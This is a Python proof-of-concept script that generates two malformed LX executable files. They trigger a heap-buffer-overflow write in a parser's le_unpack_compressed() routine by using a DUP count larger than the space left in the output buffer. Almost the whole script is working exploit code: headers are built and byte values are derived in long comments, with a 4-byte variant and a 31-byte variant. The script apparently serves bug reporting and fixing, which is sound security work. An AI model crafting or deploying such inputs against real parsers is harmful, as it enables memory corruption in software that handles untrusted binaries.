#!/usr/bin/env python3
"""Generate PoC LX binary with compressed page that triggers heap-buffer-overflow
in le_unpack_compressed() via DUP macro missing out_size bounds check.

Bug: DUP(backstep, N) at le.c:916-920 checks backstep is within already-written
data, but does NOT check N <= out_size. When a type 2 or type 3 compressed record's
DUP count exceeds remaining output space, the write overflows the heap buffer.

Trigger: Craft compressed page data that:
1. Uses type 0 (memset) to fill output buffer to near-full (out_size = 2)
2. Uses type 2 record with DUP count = 6, writing 6 bytes with only 2 available
   → 4-byte heap-buffer-overflow write (CWE-787)
"""

import struct
import os

OUTDIR = os.path.dirname(os.path.abspath(__file__))

def build_lx_compressed_overflow():
    pagesize = 64

    # Layout (standalone LX, no MZ stub)
    le_off = 0
    objtab_off = 176
    objmap_off = objtab_off + 24
    fpagetab_off = objmap_off + 8
    frectab_off = fpagetab_off + 8    # 2 entries × 4 bytes for 1 page
    restab_off = frectab_off          # empty fixup records
    enttab_off = restab_off + 4       # minimal restab: "\x00\x00\x00\x00"
    impmod_off = enttab_off + 1       # entry table: single 0x00 byte
    impproc_off = impmod_off + 1      # empty import module
    itermap_off = impproc_off + 1     # location of compressed page data
    # For compressed/iterated pages, paddr = mz_off + itermap + (page_offset << pageshift)
    # With mz_off=0, pageshift=0, page_offset=0 → paddr = itermap_off

    # --- Compressed page data ---
    # Type 0 special: b1=0, b2=count, b3=fill_byte → memset(out, b3, b2)
    # Consumes b2 bytes of out_size, need out_size to be small afterwards
    fill_count = pagesize - 2  # 62 bytes → leaves out_size = 2
    comp_data = bytearray()
    comp_data += bytes([0x00])          # b1 = 0 → special type 0
    comp_data += bytes([fill_count])     # b2 = 62
    comp_data += bytes([0x41])           # b3 = 'A'

    # Type 2 record: b1 & 3 == 2
    # b1 = (backstep_low4 << 4) | (count_mod << 2) | 2
    # N = count_mod + 3, backstep = word >> 4
    # Want: N = 6 (count_mod = 3), backstep = 1
    # b1 = (0x0 << 4) | (3 << 2) | 2 = 0x0E
    # 16-bit word (LE): [b1, byte2] → word = 0x0E + (0x00 << 8) = 0x000E
    # backstep = word >> 4 = 0x000E >> 4 = 0 → that's 0, need backstep >= 1!
    #
    # Need backstep = 1: word >> 4 = 1 → word = 0x0010
    # word LE bytes: [0x10, 0x00]
    # b1 = 0x10 → b1 & 3 = 0 → type 0, not type 2!
    #
    # Must have b1 & 3 = 2: b1 low 2 bits = 10 binary
    # b1 bits: [7:4] = backstep_low, [3:2] = count_mod, [1:0] = 2
    # Want count_mod = 3 → bits 3:2 = 11
    # Want backstep word>>4 = 1 → need bit 4 of word = 1
    # word = b1 | (byte2 << 8), so bit 4 of word = bit 4 of b1
    # b1 = 0x1E: bits = 0001_1110
    #   b1 & 3 = 2 ✓ (type 2)
    #   (b1 >> 2) & 3 = 7 & 3 = 3 → N = 6 ✓
    #   word = 0x001E, word >> 4 = 1 → backstep = 1 ✓
    comp_data += bytes([0x1E])          # b1 for type 2
    comp_data += bytes([0x00])          # byte2 for backstep

    comp_size = len(comp_data)  # 5 bytes

    # --- LX Header (176 bytes) ---
    h = bytearray(176)
    struct.pack_into('<2s', h, 0, b'LX')     # magic
    h[2] = 0                                   # border (little-endian)
    h[3] = 0                                   # worder
    struct.pack_into('<I', h, 4, 0)            # level
    struct.pack_into('<H', h, 8, 2)            # cpu = 386
    struct.pack_into('<H', h, 10, 1)           # os = OS/2
    struct.pack_into('<I', h, 12, 1)           # ver
    struct.pack_into('<I', h, 16, 0)           # mflags
    struct.pack_into('<I', h, 20, 1)           # mpages
    struct.pack_into('<I', h, 24, 1)           # startobj
    struct.pack_into('<I', h, 28, 0)           # eip
    struct.pack_into('<I', h, 32, 0)           # stackobj
    struct.pack_into('<I', h, 36, 0)           # esp
    struct.pack_into('<I', h, 40, pagesize)    # pagesize
    struct.pack_into('<I', h, 44, 0)           # pageshift = 0
    struct.pack_into('<I', h, 48, 0)           # fixupsize
    struct.pack_into('<I', h, 52, 0)           # fixupsum
    struct.pack_into('<I', h, 56, 0)           # ldrsize
    struct.pack_into('<I', h, 60, 0)           # ldrsum
    struct.pack_into('<I', h, 64, objtab_off)  # objtab
    struct.pack_into('<I', h, 68, 1)           # objcnt
    struct.pack_into('<I', h, 72, objmap_off)  # objmap
    struct.pack_into('<I', h, 76, itermap_off) # itermap (compressed data base)
    struct.pack_into('<I', h, 80, 0)           # rsrctab
    struct.pack_into('<I', h, 84, 0)           # rsrccnt
    struct.pack_into('<I', h, 88, restab_off)  # restab
    struct.pack_into('<I', h, 92, enttab_off)  # enttab
    struct.pack_into('<I', h, 96, 0)           # dirtab
    struct.pack_into('<I', h, 100, 0)          # dircnt
    struct.pack_into('<I', h, 104, fpagetab_off) # fpagetab
    struct.pack_into('<I', h, 108, frectab_off)  # frectab
    struct.pack_into('<I', h, 112, impmod_off)   # impmod
    struct.pack_into('<I', h, 116, 0)            # impmodcnt
    struct.pack_into('<I', h, 120, impproc_off)  # impproc
    struct.pack_into('<I', h, 124, 0)            # pagesum
    struct.pack_into('<I', h, 128, 0)            # datapage
    struct.pack_into('<I', h, 132, 0)            # preload
    struct.pack_into('<I', h, 136, 0)            # nrestab
    struct.pack_into('<I', h, 140, 0)            # cbnrestab

    # --- Object table entry (24 bytes) ---
    obj = bytearray(24)
    struct.pack_into('<I', obj, 0, pagesize)     # virtual_size
    struct.pack_into('<I', obj, 4, 0x10000)      # reloc_base_addr
    struct.pack_into('<I', obj, 8, 0x07)         # flags (R|W|X)
    struct.pack_into('<I', obj, 12, 1)           # page_tbl_idx (1-based)
    struct.pack_into('<I', obj, 16, 1)           # page_tbl_entries
    struct.pack_into('<I', obj, 20, 0)           # reserved

    # --- LX page map entry (8 bytes) ---
    page_entry = bytearray(8)
    struct.pack_into('<I', page_entry, 0, 0)     # page_offset (0 → paddr = itermap)
    struct.pack_into('<H', page_entry, 4, comp_size)  # page_size (compressed data size)
    struct.pack_into('<H', page_entry, 6, 5)     # page_flags = PAGE_COMPRESSED

    # --- Fixup page table (8 bytes = 2 × ut32 for 1 page) ---
    fpt = struct.pack('<II', 0, 0)  # no fixups

    # --- Minimal resident name table ---
    restab = bytes([0x00, 0x00, 0x00, 0x00])  # zero-length name + zero ordinal

    # --- Entry table ---
    enttab = bytes([0x00])  # empty

    # --- Import module name table ---
    impmod = bytes([0x00])

    # --- Import procedure name table ---
    impproc = bytes([0x00])

    # Assemble the binary
    binary = bytearray(h)
    assert len(binary) == objtab_off
    binary += obj
    assert len(binary) == objmap_off
    binary += page_entry
    assert len(binary) == fpagetab_off
    binary += fpt
    assert len(binary) == frectab_off
    binary += restab
    assert len(binary) == enttab_off
    binary += enttab
    assert len(binary) == impmod_off
    binary += impmod
    assert len(binary) == impproc_off
    binary += impproc
    assert len(binary) == itermap_off
    binary += comp_data

    return bytes(binary)


def build_type3_overflow():
    """Variant using type 3 compressed record for even larger overflow.
    Type 3: b2 = (word1 >> 6) & 0x3f → up to 63 bytes DUP."""
    pagesize = 64

    le_off = 0
    objtab_off = 176
    objmap_off = objtab_off + 24
    fpagetab_off = objmap_off + 8
    frectab_off = fpagetab_off + 8
    restab_off = frectab_off
    enttab_off = restab_off + 4
    impmod_off = enttab_off + 1
    impproc_off = impmod_off + 1
    itermap_off = impproc_off + 1

    # Compressed data for type 3 overflow:
    # 1. Type 0 special to fill most of buffer
    # 2. Type 3 record: COPY(b1_field) then DUP(bof, b2_field)
    #    b2 up to 63, COPY b1 up to 15
    #    If we fill to out_size=1, then COPY(0) + DUP(1, 63) → 63-byte overflow!

    fill_count = pagesize - 1  # 63 → leaves out_size = 1
    comp_data = bytearray()
    comp_data += bytes([0x00])          # type 0 special
    comp_data += bytes([fill_count])     # fill 63 bytes
    comp_data += bytes([0x42])           # 'B'

    # Type 3: b1 & 3 == 3
    # Reads: *offset -= 1; READ16(word1); *offset -= 1; READ16(word2)
    # b1_copy = (word1 >> 2) & 0xf    → COPY amount (0-15)
    # b2_dup = (word1 >> 6) & 0x3f    → DUP count (0-63)
    # bof = word2 >> 4                 → backstep
    #
    # Want: b1_copy = 0 (no COPY), b2_dup = 32 (large DUP), backstep = 1
    # word1: bits[1:0]=3(type), bits[5:2]=0(copy), bits[11:6]=32(dup)
    # word1 = 3 | (0 << 2) | (32 << 6) = 3 | 0 | 2048 = 0x0803
    # LE bytes: [0x03, 0x08]
    # b1 = 0x03, byte after = 0x08
    #
    # word2: backstep = word2 >> 4 = 1 → word2 = 0x0010
    # But word2 is read with *offset -= 1 overlapping with word1
    # Bytes in file: b1(0x03), b2(0x08), b3(0x10), b4(0x00)
    # Read sequence:
    #   b1 = 0x03 (READ8, offset advances by 1)
    #   offset -= 1 (back to b1)
    #   word1 = READ16 → [0x03, 0x08] = 0x0803 (offset now at b3)
    #   offset -= 1 (back to b2)
    #   word2 = READ16 → [0x08, 0x10] = 0x1008 (offset now at b4)
    #   bof = 0x1008 >> 4 = 0x100 = 256 → backstep = 256
    #   But we only wrote 63 bytes! CHECK fails.
    #
    # Need backstep <= 63 (bytes already written)
    # bof = word2 >> 4, word2 = [byte_at_offset1, byte_at_offset2]
    # We need word2 >> 4 <= 63 → word2 <= 0x03FF
    # word2 is [b2, b3] LE, so word2 = b2 + (b3 << 8)
    # b2 is the second byte of word1, so b2 = 0x08 from above
    # word2 = 0x08 + (b3 << 8), need this >> 4 <= 63
    # (0x08 + (b3<<8)) >> 4 = 0 + (b3 << 4) when b3<<8 dominates
    # Need b3 << 4 <= 63 → b3 <= 3
    # With b3 = 0: word2 = 0x0008, bof = 0, backstep = 0
    # backstep 0 → CHECK(63 >= 0) passes, then DUP reads *(out - 0) = *out (itself)
    # Hmm, backstep=0 reads from same position, which is uninitialized. Still an issue.
    #
    # With b3 = 1: word2 = 0x0108, bof = 0x0108 >> 4 = 0x10 = 16
    # backstep=16, need 63 >= 16 → passes
    #
    # Let me recalculate. After fill_count=63: out_size_total=64, out_size=1
    # out_size_total - out_size = 63 >= 16 ✓
    # Then DUP(16, 32) writes 32 bytes with only 1 byte of space → 31-byte overflow!

    comp_data += bytes([0x03])  # b1 (type 3)
    comp_data += bytes([0x08])  # second byte of word1
    comp_data += bytes([0x01])  # third byte (second byte of word2)
    comp_data += bytes([0x00])  # fourth byte (padding, may be read)

    comp_size = len(comp_data)

    # Build header (same structure as above)
    h = bytearray(176)
    struct.pack_into('<2s', h, 0, b'LX')
    struct.pack_into('<H', h, 8, 2)
    struct.pack_into('<H', h, 10, 1)
    struct.pack_into('<I', h, 12, 1)
    struct.pack_into('<I', h, 20, 1)      # mpages
    struct.pack_into('<I', h, 24, 1)      # startobj
    struct.pack_into('<I', h, 40, pagesize)
    struct.pack_into('<I', h, 44, 0)      # pageshift
    struct.pack_into('<I', h, 64, objtab_off)
    struct.pack_into('<I', h, 68, 1)      # objcnt
    struct.pack_into('<I', h, 72, objmap_off)
    struct.pack_into('<I', h, 76, itermap_off)  # itermap
    struct.pack_into('<I', h, 88, restab_off)
    struct.pack_into('<I', h, 92, enttab_off)
    struct.pack_into('<I', h, 104, fpagetab_off)
    struct.pack_into('<I', h, 108, frectab_off)
    struct.pack_into('<I', h, 112, impmod_off)
    struct.pack_into('<I', h, 116, 0)
    struct.pack_into('<I', h, 120, impproc_off)

    obj = bytearray(24)
    struct.pack_into('<I', obj, 0, pagesize)
    struct.pack_into('<I', obj, 4, 0x10000)
    struct.pack_into('<I', obj, 8, 0x07)
    struct.pack_into('<I', obj, 12, 1)
    struct.pack_into('<I', obj, 16, 1)

    page_entry = bytearray(8)
    struct.pack_into('<I', page_entry, 0, 0)
    struct.pack_into('<H', page_entry, 4, comp_size)
    struct.pack_into('<H', page_entry, 6, 5)  # PAGE_COMPRESSED

    fpt = struct.pack('<II', 0, 0)
    restab = bytes([0x00, 0x00, 0x00, 0x00])
    enttab = bytes([0x00])
    impmod = bytes([0x00])
    impproc = bytes([0x00])

    binary = bytearray(h) + obj + page_entry + fpt + restab + enttab + impmod + impproc + comp_data
    return bytes(binary)


if __name__ == '__main__':
    # Type 2 DUP overflow (4-byte overflow)
    data = build_lx_compressed_overflow()
    path = os.path.join(OUTDIR, 'poc_compressed_heap_overflow_type2.le')
    with open(path, 'wb') as f:
        f.write(data)
    print(f'Generated type2 PoC: {path} ({len(data)} bytes)')

    # Type 3 DUP overflow (31-byte overflow)
    data = build_type3_overflow()
    path = os.path.join(OUTDIR, 'poc_compressed_heap_overflow_type3.le')
    with open(path, 'wb') as f:
        f.write(data)
    print(f'Generated type3 PoC: {path} ({len(data)} bytes)')
